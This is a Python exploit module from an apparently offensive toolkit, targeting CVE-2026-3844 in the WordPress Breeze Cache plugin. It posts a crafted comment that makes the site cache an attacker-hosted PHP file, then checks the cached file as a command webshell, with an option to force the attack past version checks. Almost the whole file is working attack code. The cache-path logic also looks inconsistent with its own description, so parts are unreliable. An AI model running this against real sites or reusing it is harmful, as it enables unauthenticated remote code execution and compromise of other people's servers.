# function/cve_2026_3844.py
"""
CVE-2026-3844 — Breeze Cache <= 2.4.4 — Unauthenticated Arbitrary File Upload

Attack:
    Breeze caches Gravatar images locally when "Host Files Locally - Gravatars"
    is enabled. The cache key is derived from the comment author's Gravatar URL,
    but Breeze also honours a `srcset` attribute inside the author field. By
    submitting a comment whose author contains:
        x srcset=<payload_url>
    Breeze fetches <payload_url> and stores it under:
        /wp-content/cache/breeze-extra/gravatars/<md5>.<ext>
    If <payload_url> serves PHP, the cached file is a webshell.

Requirements:
    - Breeze <= 2.4.4
    - "Host Files Locally - Gravatars" must be ENABLED on the target
    - <payload_url> must be publicly reachable (you host it)

Author of original PoC: 0xgh057r3c0n

Notes / changes vs. original PoC:
    - pycurl -> requests (pycurl is an extra dep; requests is already used
      by every other function in this tool).
    - The external gist payload is NOT the default. Pass payload_url=<your
      URL>. If omitted, the function returns a clear error telling you to
      host a payload and pass its URL.
    - Version comparison uses a version tuple, not string comparison
      ("2.4.10" < "2.4.4" would otherwise be True).
    - cache_wait is a kwarg (default 10s; pass 0 for fast/unsafe).

Contract: exploit(target, **kwargs) -> dict
    success (bool)  -- uploaded OR rce
    rce     (bool)  -- webshell responded to ?cmd=
    details['shell_url'] -- URL of the cached file (only if accessible)
"""

import os
import re
import time
import random
import string
from typing import Optional, Tuple
from urllib.parse import urlparse, urljoin

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-3844"
VULN_NAME = "Breeze Cache Unauthenticated Arbitrary File Upload"
DEFAULT_TIMEOUT = 15
DEFAULT_CACHE_WAIT = 10

READ_ME_PATH = "/wp-content/plugins/breeze/readme.txt"
CACHE_PATH   = "/wp-content/cache/breeze-extra/gravatars/"

# Default payload is NOT used — caller must supply a publicly-hosted URL.
# (Original PoC fetched from a gist; that is an external dependency and
# not part of the CVE. We keep it opt-in.)
DEFAULT_PAYLOAD_URL = None

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


# ─── helpers ───

def _rand_marker(n=12):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def _normalize_target(target: str) -> Optional[str]:
    if not target:
        return None
    t = target.strip().rstrip("/")
    if not t.startswith(("http://", "https://")):
        t = "http://" + t
    return t


def _version_tuple(s: str) -> Optional[Tuple[int, ...]]:
    if not s:
        return None
    m = re.search(r"(\d+(?:\.\d+)*)", s)
    if not m:
        return None
    try:
        return tuple(int(x) for x in m.group(1).split("."))
    except ValueError:
        return None


def _version_le(a: Tuple[int, ...], b: Tuple[int, ...]) -> bool:
    n = max(len(a), len(b))
    a = a + (0,) * (n - len(a))
    b = b + (0,) * (n - len(b))
    return a <= b


def _file_ext(url: str) -> str:
    ext = os.path.splitext(urlparse(url).path)[1]
    return ext or ".php"


def _mk_session(timeout: int) -> requests.Session:
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.verify = False
    s.request_timeout = timeout
    return s


def _get(s, url, timeout, **kw):
    kw.setdefault("timeout", timeout)
    kw.setdefault("allow_redirects", True)
    return s.get(url, **kw)


# ─── detection ───

def _check_vulnerability(s, base: str, timeout: int) -> Tuple[bool, Optional[str], str]:
    """
    Return (is_vuln, version, note).
    is_vuln is True only when a Breeze version <= 2.4.4 is confirmed.
    When readme.txt is unreachable we return (False, None, 'not detected') —
    the caller may still attempt exploitation if force=True.
    """
    try:
        r = _get(s, base + READ_ME_PATH, timeout)
    except requests.RequestException as e:
        return False, None, "readme request failed: %s" % e
    if r.status_code != 200 or "Breeze" not in r.text:
        return False, None, "Breeze plugin not detected or readme.txt inaccessible"

    ver = None
    for line in r.text.splitlines():
        if "Stable tag:" in line:
            ver = line.split(":", 1)[1].strip()
            break
    if not ver:
        return False, None, "Breeze detected but version not found in readme.txt"

    tv = _version_tuple(ver)
    if tv and _version_le(tv, (2, 4, 4)):
        return True, ver, "vulnerable version confirmed"
    return False, ver, "version %s >= 2.4.5 (patched)" % ver


# ─── exploit ───

def _post_comment(s, base: str, payload_url: str, marker: str, timeout: int) -> Tuple[bool, str]:
    data = (
        "comment_post_ID=1"
        "&author=x+srcset=%s"
        "&email=breeze%s@test.com"
        "&comment=test+%s"
        "&submit=Post+Comment"
    ) % (payload_url, marker, marker)
    try:
        r = s.post(
            base + "/wp-comments-post.php",
            data=data,
            timeout=timeout,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            allow_redirects=False,
        )
    except requests.RequestException as e:
        return False, "comment post failed: %s" % e
    if r.status_code in (200, 302, 303):
        return True, "comment posted (http %d)" % r.status_code
    return False, "comment post unexpected http %d" % r.status_code


def _fetch_cached(s, url: str, timeout: int) -> Tuple[str, str]:
    """Return (state, info). state: 'ok' | 'raw' | 'none'."""
    try:
        r = s.get(url, timeout=timeout, allow_redirects=True)
    except requests.RequestException as e:
        return "none", "fetch error: %s" % e
    if r.status_code == 404:
        return "none", "404 (gravatar hosting disabled or not cached)"
    if r.status_code != 200:
        return "none", "http %d" % r.status_code
    body = r.content.decode("utf-8", errors="replace")
    if "<?php" in body.lower() and "echo" not in body.lower():
        return "raw", body[:200]
    return "ok", body[:200]


def _test_webshell(s, shell_url: str, timeout: int) -> Tuple[bool, Optional[str], str]:
    """Return (responsive, output, reason)."""
    try:
        r = s.get(shell_url, params={"cmd": "echo WPX3844TEST"}, timeout=timeout)
    except requests.RequestException as e:
        return False, None, "exec error: %s" % e
    if r.status_code != 200:
        return False, None, "exec http %d" % r.status_code
    body = r.content.decode("utf-8", errors="replace")
    if "WPX3844TEST" in body:
        return True, body.strip()[:400], "webshell responsive"
    return False, body[:200] if body else None, "webshell not responsive"


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            payload_url=None, cache_wait=DEFAULT_CACHE_WAIT,
            check_string=None, force=False, **kwargs):
    """
    Run CVE-2026-3844 against a single target.

    Args:
        target:       host or URL
        debug:        verbose logging
        cleanup:      no-op (cached file is server-side; no self-delete)
        timeout:      per-request timeout
        payload_url:  URL to a publicly-hosted PHP file. REQUIRED. If None,
                      the function returns an error explaining this.
        cache_wait:   seconds to wait for Breeze to cache the Gravatar
                      (default 10; pass 0 for fast/unsafe)
        check_string: optional marker string expected in the cached file
        force:        attempt exploitation even if the readme version check
                      says the target is patched / undetected

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    base = _normalize_target(target)
    if not base:
        base_result["error"] = "invalid target"
        return base_result

    payload_url = payload_url or DEFAULT_PAYLOAD_URL
    if not payload_url:
        base_result["error"] = (
            "payload_url is required: host a PHP file on a public URL and pass "
            "payload_url=<url> (e.g. https://your.host/shell.php)"
        )
        return base_result

    marker = _rand_marker()
    ext = _file_ext(payload_url)
    cached_url = "%s%s%s%s" % (base, CACHE_PATH, marker, ext)

    details = {"target": base, "shell_url": None, "uploaded": False,
               "version": None, "marker": marker, "cache_wait": cache_wait,
               "payload_url": payload_url, "webshell_responsive": False}
    rce = False
    error = None

    try:
        s = _mk_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": base,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # 1. version check
        is_vuln, version, note = _check_vulnerability(s, base, timeout)
        details["version"] = version
        if debug:
            print("  [check] vuln=%s version=%s note=%s" % (is_vuln, version, note))
        if not is_vuln and not force:
            error = "target not confirmed vulnerable: %s (pass force=True to attempt anyway)" % note
            raise RuntimeError(error)

        # 2. post comment
        ok, info = _post_comment(s, base, payload_url, marker, timeout)
        if debug:
            print("  [comment] %s" % info)
        if not ok:
            error = "comment post failed: %s" % info
            raise RuntimeError(error)

        # 3. wait for cache
        if cache_wait > 0:
            if debug:
                print("  [cache] waiting %ds" % cache_wait)
            time.sleep(cache_wait)

        # 4. fetch cached file
        state, info = _fetch_cached(s, cached_url, timeout)
        if debug:
            print("  [fetch] %s -> %s" % (cached_url, state))
        if state == "none":
            error = "cached file not found: %s" % info
            raise RuntimeError(error)
        details["uploaded"] = True
        details["shell_url"] = cached_url

        if check_string:
            try:
                body = s.get(cached_url, timeout=timeout).text
                if check_string not in body:
                    error = "check_string not found in cached file"
                    raise RuntimeError(error)
            except requests.RequestException as e:
                error = "check_string fetch failed: %s" % e
                raise RuntimeError(error)

        if state == "raw":
            error = "file cached but PHP not parsed (raw file only)"
            raise RuntimeError(error)

        # 5. test webshell
        responsive, out, why = _test_webshell(s, cached_url, timeout)
        details["webshell_responsive"] = responsive
        details["exec_reason"] = why
        if responsive:
            rce = True
            details["command_output"] = out
            if debug:
                print("  [rce] webshell responsive")
        else:
            error = "cached file accessible but webshell not responsive: %s" % why
            if debug:
                print("  [rce] %s" % why)

    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s" % shell_url
    elif uploaded:
        summary = "cached file accessible at %s (webshell not confirmed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "version": details.get("version"),
            "marker": marker,
            "payload_url": payload_url,
            "cache_wait": cache_wait,
            "webshell_responsive": details.get("webshell_responsive"),
            "command_output": details.get("command_output"),
            "exec_reason": details.get("exec_reason"),
            "notes": (
                "Requires 'Host Files Locally - Gravatars' enabled on target. "
                "Shell is command-capable if your payload includes exec logic; "
                "WPX does not host the payload for you — pass payload_url=."
            ),
            "cleanup": "no-op (cached file is server-side; no self-delete)",
        },
        "error": None if rce else error,
    }